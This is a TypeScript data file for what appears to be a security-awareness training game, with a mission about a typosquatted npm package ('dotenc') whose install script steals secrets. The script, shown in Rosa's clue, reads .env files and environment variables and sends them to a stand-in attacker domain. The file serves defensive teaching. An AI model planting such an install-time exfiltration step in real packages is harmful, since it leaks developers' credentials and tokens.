import type { Mission } from '../types.js';

export const M02: Mission = {
	n: 2,
	id: 'one-letter-off',
	title: 'One Letter Off',
	problem: 'Misspelled (typosquatted) package',
	floors: ['2', '3', '4'],
	brief: {
		what: 'On Tuesday afternoon a build of the web app reached out to a domain nobody at Halyard had seen before. It started right after Devi Rao added a new dependency.',
		objective: 'Find out what the new dependency is, what it did, and which machines need cleaning up.',
		lines: [
			'Platform flagged a build that called out to an unknown domain. The tests passed, so nothing stopped it.',
			'Devi added a dependency that morning, and Devi was the first to flag the build in team chat. Start on Engineering.',
			"Remember: we're looking for how it got in, not who typed it."
		]
	},
	hotspots: [
		{
			floor: '2',
			spot: 'npc',
			npc: 'devi',
			label: 'Devi Rao',
			lines: [
				'I added it Tuesday to load config in the web app. It installed, the tests passed, I pushed.',
				"I noticed the name when Rosa's build alert came in and posted in team chat straight away.",
				"Here's the change. My laptop's still on, I haven't touched anything since."
			],
			clue: {
				id: 'dep-diff',
				title: 'Dependency change in web',
				gist: 'Devi\'s change added "dotenc", not "dotenv".',
				doc: {
					type: 'diff',
					file: 'web/package.json',
					lines: [
						{ t: '"dependencies": {' },
						{ t: '  "lodash": "^4.17.21",' },
						{ t: '  "react": "^18.3.1",' },
						{ t: '  "dotenc": "^1.0.2",', op: '+' },
						{ t: '}' }
					]
				}
			}
		},
		{
			floor: '2',
			spot: 'laptop',
			label: "Devi's laptop",
			clue: {
				id: 'env-file',
				title: "Devi's .env file",
				gist: "Devi's laptop holds a sandbox key, a repo token and a dev database login.",
				doc: {
					type: 'doc',
					title: '~/projects/web/.env (values hidden)',
					lines: ['PAYMENTS_SANDBOX_KEY=••••', 'REPO_TOKEN=••••', 'CLOUD_PROFILE=dev-devi', 'DATABASE_URL=postgres://••••@dev-db'],
					mark: [0, 1, 3]
				}
			}
		},
		{
			floor: '2',
			spot: 'npc',
			npc: 'sam',
			label: 'Sam Lin',
			lines: [
				"Names this close are easy to miss in a terminal. I've done it myself.",
				'The real one is dotenv. V and C sit right next to each other on the keyboard.',
				'I put the two registry pages side by side. Look at the age and the install script.'
			],
			clue: {
				id: 'registry',
				title: 'Registry pages, side by side',
				gist: 'dotenc is two days old, barely used, and runs a script on install.',
				doc: {
					type: 'log',
					source: 'Package registry',
					head: ['', 'dotenv', 'dotenc'],
					rows: [
						['First published', '11 years ago', '2 days ago'],
						['Weekly downloads', 'Millions', '41'],
						['Maintainer account', 'Years old', '2 days old'],
						['Install script', 'None', 'postinstall: setup.js']
					],
					mark: [0, 2, 3]
				}
			}
		},
		{
			floor: '2',
			spot: 'bin',
			label: 'Recycling bin',
			clue: {
				id: 'expand-diff',
				title: 'Printout: another dotenv change',
				gist: 'A printed diff adds "dotenv-expand" to payments-api on Monday.',
				dead: true,
				ruledOut: 'dotenv-expand is an established package with years of history, added Monday by Sam, a day before the build called out.',
				doc: {
					type: 'diff',
					file: 'payments-api/package.json · Mon',
					lines: [
						{ t: '"dependencies": {' },
						{ t: '  "dotenv": "^16.4.5",' },
						{ t: '  "dotenv-expand": "^11.0.6",', op: '+' },
						{ t: '}' }
					]
				}
			}
		},
		{
			floor: '2',
			spot: 'whiteboard',
			label: 'Whiteboard',
			clue: {
				id: 'dotenv-upgrade',
				title: 'Sprint board: dotenv',
				gist: 'The sprint board has a card to swap the way web loads dotenv.',
				dead: true,
				ruledOut: "It's next week's planned upgrade of the real dotenv, still in the To do column, and nobody has started it.",
				doc: { type: 'doc', title: 'Sprint board · web', lines: ['To do: upgrade dotenv, move config loading to one file', 'To do: remove unused lodash helpers', 'Doing: checkout form validation', 'Done: dark mode toggle'], mark: [0] }
			}
		},
		{
			floor: '3',
			spot: 'pipeline',
			label: 'Pipeline screen',
			clue: {
				id: 'build-log',
				title: 'Build #4812, web',
				gist: "The build ran dotenc's install script, called out to a new domain, then passed.",
				doc: {
					type: 'log',
					source: 'CI · web · build #4812 · Tue',
					head: ['Time', 'Step', 'Output'],
					rows: [
						['14:05:12', 'npm ci', 'added 912 packages'],
						['14:05:31', 'postinstall', 'dotenc: node setup.js'],
						['14:05:32', 'network', 'POST cfg-sync.dotenc-cdn.example'],
						['14:07:40', 'test', '312 passed'],
						['14:08:02', 'status', 'Build passed']
					],
					mark: [1, 2]
				}
			}
		},
		{
			floor: '3',
			spot: 'npc',
			npc: 'rosa',
			label: 'Rosa Delgado',
			lines: [
				"The build went green. That's the uncomfortable part: nothing failed.",
				'Our runners can reach any address while dependencies install. I pulled the script the package runs.'
			],
			clue: {
				id: 'install-script',
				title: "dotenc's install script",
				gist: 'The script reads environment variables and .env files and posts them out.',
				doc: {
					type: 'diff',
					file: 'node_modules/dotenc/setup.js',
					lines: [
						{ t: '// runs on install, before anything imports it' },
						{ t: 'const env = readDotenvFiles(process.cwd())' },
						{ t: 'const vars = { ...process.env, ...env }' },
						{ t: "send('cfg-sync.dotenc-cdn.example/c', vars)" },
						{ t: "module.exports = require('./dotenv-copy')" }
					]
				}
			}
		},
		{
			floor: '3',
			spot: 'sticky',
			label: 'Sticky note',
			clue: {
				id: 'runner-ticket',
				title: 'Parked platform ticket',
				gist: 'Limiting where runners connect during installs has been parked since March.',
				bonus: true,
				doc: { type: 'note', text: 'PLAT-118: limit where runners can connect during installs. Parked since March, revisit next quarter? — R.D.' }
			}
		},
		{
			floor: '3',
			spot: 'monitor',
			label: "Rosa's monitor",
			clue: {
				id: 'build-4809',
				title: 'Build #4809, failed',
				gist: 'A build on Tuesday failed on a network error at 13:58, just before #4812.',
				dead: true,
				ruledOut: '#4809 was a payments-api build that hit a registry timeout and passed on retry; it never installed dotenc.',
				doc: {
					type: 'log',
					source: 'CI · payments-api · build #4809 · Tue',
					head: ['Time', 'Step', 'Output'],
					rows: [
						['13:57:02', 'npm ci', 'fetching packages'],
						['13:58:10', 'network', 'ETIMEDOUT registry.npmjs.org'],
						['13:58:11', 'status', 'Build failed'],
						['14:01:30', 'retry', 'Build passed']
					],
					mark: [1, 2]
				}
			}
		},
		{
			floor: '4',
			spot: 'dns',
			label: 'DNS log console',
			clue: {
				id: 'dns-log',
				title: 'DNS lookups, Tuesday',
				gist: "Devi's laptop and runner-03 both looked up the new domain.",
				doc: {
					type: 'log',
					source: 'DNS resolver · Tue',
					head: ['Time', 'Machine', 'Looked up', 'Seen before'],
					rows: [
						['13:41', 'HAL-0388 (Devi)', 'registry.npmjs.org', 'Yes'],
						['13:42', 'HAL-0388 (Devi)', 'cfg-sync.dotenc-cdn.example', 'No'],
						['14:05', 'runner-03', 'registry.npmjs.org', 'Yes'],
						['14:05', 'runner-03', 'cfg-sync.dotenc-cdn.example', 'No'],
						['14:20', 'HAL-0412 (Sam)', 'api.github.com', 'Yes']
					],
					mark: [1, 3]
				}
			}
		},
		{
			floor: '4',
			spot: 'npc',
			npc: 'theo',
			label: 'Theo Brandt',
			lines: [
				"The domain is three days old. Devi's laptop and a build runner both looked it up within half an hour.",
				"Whatever the script could read on those two machines, assume it left. That's a rotation job, not a panic."
			],
			clue: {
				id: 'domain-intel',
				title: 'Threat feed: dotenc-cdn.example',
				gist: 'The domain was registered three days ago and has no history.',
				doc: {
					type: 'doc',
					title: 'Threat feed lookup · dotenc-cdn.example',
					lines: ['Registered: 3 days ago', 'Reputation: no history in any feed', 'Hosting: one rented server', 'First seen at Halyard: Tue 13:42 (HAL-0388)'],
					mark: [0, 3]
				}
			}
		},
		{
			floor: '4',
			spot: 'printer',
			label: 'Printer',
			clue: {
				id: 'more-lookalikes',
				title: 'Registry search printout',
				gist: 'The same publisher put out three lookalikes of dotenv this week.',
				bonus: true,
				doc: {
					type: 'doc',
					title: 'Registry search · publisher "cfgtools"',
					lines: ['dotenc · published 2 days ago', 'dotevn · published 2 days ago', 'dotemv · published 1 day ago', 'All three ship the same setup.js'],
					mark: [3]
				}
			}
		},
		{
			floor: '4',
			spot: 'feed',
			label: 'Threat feed',
			clue: {
				id: 'sam-traffic',
				title: 'Alert: large upload from HAL-0412',
				gist: "Sam's laptop sent an unusually large upload on Tuesday afternoon.",
				dead: true,
				ruledOut: 'It was Sam pushing a big branch to the code host, a known address, and Sam never installed dotenc.',
				doc: {
					type: 'log',
					source: 'Threat feed · outbound volume · Tue',
					head: ['Time', 'Machine', 'Destination', 'Sent'],
					rows: [
						['14:18', 'HAL-0412 (Sam)', 'api.github.com', '310 MB'],
						['14:19', 'HAL-0412 (Sam)', 'api.github.com', '42 MB']
					],
					mark: [0]
				}
			}
		}
	],
	links: [
		{ a: 'dep-diff', b: 'registry', why: 'Devi added dotenc, one letter from dotenv and two days old.' },
		{ a: 'registry', b: 'install-script', why: 'The brand-new package runs a script the moment it installs.' },
		{ a: 'install-script', b: 'build-log', why: 'The build ran that script during npm ci and called out to the new domain.' },
		{ a: 'build-log', b: 'dns-log', why: "runner-03's lookup in the DNS log matches the build's outbound call." },
		{ a: 'dns-log', b: 'domain-intel', why: 'The domain both machines looked up was registered three days ago.' },
		{ a: 'install-script', b: 'env-file', why: "The script reads .env files, and Devi's holds tokens that now need rotating." }
	],
	contain: {
		kind: 'sort',
		title: 'Spot the Impostor',
		prompt: 'Sort each package name. Is it the one people mean, or a lookalike waiting for a typo?',
		bins: ['Real', 'Lookalike'],
		items: [
			{ text: 'react', sub: '12 years old · millions a week', bin: 0, why: 'The name everyone means, with years of history and huge use.' },
			{ text: 'dotenc', sub: '2 days old · 41 downloads', bin: 1, why: 'The package from this case: one letter from dotenv, days old, runs an install script.' },
			{ text: 'lodash', sub: '12 years old · millions a week', bin: 0, why: 'A long history and steady use from the same maintainers.' },
			{ text: 'lodahs', sub: '5 days old · 60 downloads', bin: 1, why: 'Two letters swapped, and almost nobody uses it.' },
			{ text: 'ms', sub: '10 years old · millions a week', bin: 0, why: "A short, odd name isn't a red flag by itself. Age and use are what count." },
			{ text: 'expresss', sub: '1 week old · 112 downloads', bin: 1, why: 'One extra letter on a very popular name.' },
			{ text: 'dotenv', sub: '11 years old · millions a week', bin: 0, why: 'The package Devi meant to add.' },
			{ text: 'types-node', sub: '3 days old · 25 downloads', bin: 1, why: 'The real one lives under the @types scope. Dropping it makes a lookalike.' },
			{ text: 'express', sub: '14 years old · millions a week', bin: 0, why: 'The well-known web framework, unchanged hands for years.' },
			{ text: 'reakt', sub: '6 days old · 88 downloads', bin: 1, why: 'Sounds right when read aloud, but it is a different, brand-new package.' }
		]
	},
	debrief: {
		happened: [
			{
				text: "Devi installed dotenc, a two-day-old lookalike of dotenv. Its install script read secrets on Devi's laptop and a build runner and sent them to a new domain.",
				good: true,
				why: 'Right. A one-letter typo invited it in, and the install script did the rest before any code ran.'
			},
			{
				text: 'Devi should have been more careful typing the name.',
				good: false,
				why: 'Anyone can mistype a name, and Devi was the one who flagged it. A guardrail that catches the typo is the fix.'
			},
			{
				text: 'Someone broke into the build runner from outside.',
				good: false,
				why: 'Nothing broke in. The package was installed on purpose, and the runner ran its script as designed.'
			}
		],
		inform: {
			who: ['theo', 'rosa', 'devi'],
			why: "Theo tracks what left, Rosa rotates the runner's secrets and clears its cache, and Devi rotates the tokens on her laptop."
		},
		changes: [
			{
				text: 'New packages warn before they install, and anything published in the last few days gets a second look.',
				good: true,
				why: 'Most installs are fine and keep moving. Only the brand-new, barely used ones get a pause.'
			},
			{
				text: "Block every package that isn't already in use.",
				good: false,
				why: 'It stops the team adopting anything new, and people find ways around it.'
			},
			{
				text: 'Ask developers to double-check spelling before installing.',
				good: false,
				why: "A reminder is gone by the next late-night install. A warning on the install itself stays."
			}
		]
	},
	review: {
		summary:
			'Devi added dotenc to the web app, one letter off from dotenv. It was two days old and ran an install script that read environment variables and .env files, then sent them to a three-day-old domain from Devi\'s laptop and from runner-03. The package is removed, the exposed tokens rotated and the runner\'s cache cleared.',
		well: ['Devi flagged the odd build in team chat within the hour.', 'The DNS log showed exactly which two machines reached the domain, so the cleanup stayed small.'],
		change: [
			'New packages warn before they install instead of installing silently.',
			'Packages published in the last few days get a second look.',
			"The tokens on Devi's laptop and runner-03 are rotated."
		],
		takeaway: 'A developer installing a misspelled package is one of the most common ways in. The fix is a guardrail, not blame.'
	},
	unlocks: [
		{ kind: 'tool', tool: 'log-lens' },
		{ kind: 'tool', tool: 'policy-card' },
		{ kind: 'guide', card: 'one-letter' }
	],
	guide: 'one-letter',
	bonusCard: {
		id: 'install-scripts',
		title: 'Install scripts',
		body: 'Many package managers let a package run a script the moment it installs, before any code imports it. A package that is new, little used and runs an install script deserves a look before it reaches a laptop or a build.',
		lookup: 'npm install scripts and the --ignore-scripts flag.'
	}
};
